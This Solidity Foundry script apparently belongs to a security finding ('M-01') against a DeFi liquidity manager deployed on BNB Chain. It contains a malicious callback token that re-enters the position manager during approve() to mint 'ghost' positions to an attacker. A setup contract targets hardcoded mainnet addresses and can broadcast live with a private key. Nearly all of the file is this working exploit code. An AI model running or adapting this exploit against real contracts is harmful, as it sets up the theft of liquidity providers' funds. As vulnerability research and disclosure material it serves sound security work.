// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function envOr(string calldata name, bool defaultValue) external returns (bool);
    function envOr(string calldata name, uint256 defaultValue) external returns (uint256);
    function envString(string calldata name) external returns (string memory);
    function envUint(string calldata name) external returns (uint256);
    function envAddress(string calldata name) external returns (address);
    function addr(uint256 privateKey) external returns (address);
    function deal(address who, uint256 newBalance) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function approve(address,uint256) external returns (bool);
    function transfer(address,uint256) external returns (bool);
    function transferFrom(address,address,uint256) external returns (bool);
}
interface IWBNB is IERC20 { function deposit() external payable; }
interface IPermit2 { function approve(address token, address spender, uint160 amount, uint48 expiration) external; }
struct PoolKey { address currency0; address currency1; uint24 fee; int24 tickSpacing; address hooks; }
struct V4Rung { int24 tickLower; int24 tickUpper; uint256 liquidity; uint128 amount0Max; uint128 amount1Max; }
interface IDeltaLadderManagerV4 {
    function openV4(PoolKey calldata key, V4Rung[] calldata rungs, uint256 deadline) external payable returns (uint256[] memory tokenIds);
    function ownerOfV4(uint256 tokenId) external view returns (address);
    function closeV4Batch(uint256[] calldata tokenIds, uint128[] calldata amount0Mins, uint128[] calldata amount1Mins, bytes[] calldata feeHookData, bytes[] calldata closeHookData, uint256 deadline) external;
    function openPaused() external view returns (bool);
}
interface IPositionManager {
    function nextTokenId() external view returns (uint256);
    function ownerOf(uint256 tokenId) external view returns (address);
    function transferFrom(address from, address to, uint256 tokenId) external;
    function modifyLiquidities(bytes calldata unlockData, uint256 deadline) external payable;
}
interface IPoolManager { function initialize(PoolKey calldata key, uint160 sqrtPriceX96) external returns (int24 tick); }

contract CallbackToken {
    string public constant name = "Callback Token";
    string public constant symbol = "CB";
    uint8 public constant decimals = 18;
    uint256 public totalSupply;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    address public manager; address public posm; address public permit2; address public other;
    PoolKey public key; address public ghostTo; uint256 public ghosts; uint256 public firstGhost;
    uint256 public ghostLiquidity = 1e12;

    function init(address manager_, PoolKey calldata k, address posm_, address permit2_) external {
        manager = manager_; key = k; posm = posm_; permit2 = permit2_;
        other = k.currency0 != address(this) ? k.currency0 : k.currency1;
        allowance[address(this)][permit2_] = type(uint256).max;
        allowance[address(this)][posm_] = type(uint256).max;
        IERC20(other).approve(permit2_, type(uint256).max);
        IPermit2(permit2_).approve(address(this), posm_, type(uint160).max, type(uint48).max);
        IPermit2(permit2_).approve(other, posm_, type(uint160).max, type(uint48).max);
    }
    function mint(address to, uint256 amount) external { totalSupply += amount; balanceOf[to] += amount; }
    function fundOther(address token, uint256 amount) external { IERC20(token).transferFrom(msg.sender, address(this), amount); }
    function arm(address to, uint256 n) external { ghostTo = to; ghosts = n; }
    function approve(address spender, uint256 value) external returns (bool) {
        allowance[msg.sender][spender] = value;
        if (msg.sender == manager && spender == permit2 && value == 0 && ghosts > 0) {
            uint256 n = ghosts;
            ghosts = 0;
            firstGhost = IPositionManager(posm).nextTokenId();
            bytes memory actions = new bytes(n + 1);
            bytes[] memory params = new bytes[](n + 1);
            for (uint256 i; i < n; i++) {
                actions[i] = bytes1(uint8(0x02)); // MINT_POSITION
                params[i] = abi.encode(key, int24(-600), int24(600), ghostLiquidity, type(uint128).max, type(uint128).max, ghostTo, bytes(""));
            }
            actions[n] = bytes1(uint8(0x0d)); // SETTLE_PAIR
            params[n] = abi.encode(key.currency0, key.currency1);
            IPositionManager(posm).modifyLiquidities(abi.encode(actions, params), block.timestamp);
        }
        return true;
    }
    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount; balanceOf[to] += amount; return true;
    }
    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 a = allowance[from][msg.sender];
        if (a != type(uint256).max) allowance[from][msg.sender] = a - amount;
        balanceOf[from] -= amount; balanceOf[to] += amount; return true;
    }
}

/// @notice NO-GO broadcast package: creates the M-01 ghost beneficiary record on BSC only.
/// Theft still requires a victim to accept a ghost NFT, add liquidity, and move the NFT into the manager.
contract DeltaGhostSetup {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant MGR4 = 0xc774edbEaf3e190b8fE9B9EBC753b58408949430;
    address constant POSM = 0x7A4a5c919aE2541AeD11041A1AEeE68f1287f95b;
    address constant PM = 0x28e2Ea090877bF75740558f6BFB36A5ffeE9e9dF;
    address constant PERMIT2 = 0x000000000022D473030F116dDEE9F6B43aC78BA3;
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;

    event GhostSetup(address indexed attacker, address callbackToken, uint256 firstGhost, uint256 idsLength, uint256 ghostCount);

    receive() external payable {}

    function run() external {
        string memory rpc = vm.envString("RPC_URL");
        rpc; // RPC_URL is also passed to forge --rpc-url by run.sh
        require(block.chainid == 56, "wrong chain id; expected BSC 56");
        require(!IDeltaLadderManagerV4(MGR4).openPaused(), "BSC V4 manager is paused");

        bool dry = vm.envOr("DRY_RUN", true);
        address attacker;
        if (dry) {
            attacker = vm.envAddress("ATTACKER_ADDRESS");
            vm.deal(attacker, 1 ether);
            vm.startPrank(attacker);
        } else {
            uint256 pk = vm.envUint("PRIVATE_KEY");
            attacker = vm.addr(pk);
            vm.startBroadcast(pk);
        }

        CallbackToken cb = new CallbackToken();
        PoolKey memory key;
        if (address(cb) < WBNB) {
            key = PoolKey(address(cb), WBNB, 3000, 60, address(0));
        } else {
            key = PoolKey(WBNB, address(cb), 3000, 60, address(0));
        }
        IPoolManager(PM).initialize(key, uint160(1 << 96));
        cb.init(MGR4, key, POSM, PERMIT2);

        uint256 ghosts = vm.envOr("GHOST_COUNT", uint256(3));
        uint256 fundWei = vm.envOr("FUND_WEI", uint256(10000000000000)); // 0.00001 BNB
        uint256 ghostFund = fundWei / 2;
        IWBNB(WBNB).deposit{value: fundWei}();
        IWBNB(WBNB).approve(address(cb), type(uint256).max);
        cb.fundOther(WBNB, ghostFund);
        cb.mint(attacker, 1 ether);
        cb.mint(address(cb), 1 ether);
        IERC20(WBNB).approve(MGR4, type(uint256).max);
        IERC20(address(cb)).approve(MGR4, type(uint256).max);

        cb.arm(attacker, ghosts);
        V4Rung[] memory rungs = new V4Rung[](1);
        uint256 rungLiquidity = vm.envOr("RUNG_LIQUIDITY", uint256(1e9));
        uint128 maxWbnb = uint128(fundWei / 5);
        rungs[0] = V4Rung(int24(-600), int24(600), rungLiquidity, maxWbnb, uint128(1 ether));
        uint256[] memory ids = IDeltaLadderManagerV4(MGR4).openV4(key, rungs, block.timestamp + 600);
        emit GhostSetup(attacker, address(cb), cb.firstGhost(), ids.length, ghosts);

        if (dry) { vm.stopPrank(); } else { vm.stopBroadcast(); }
    }
}
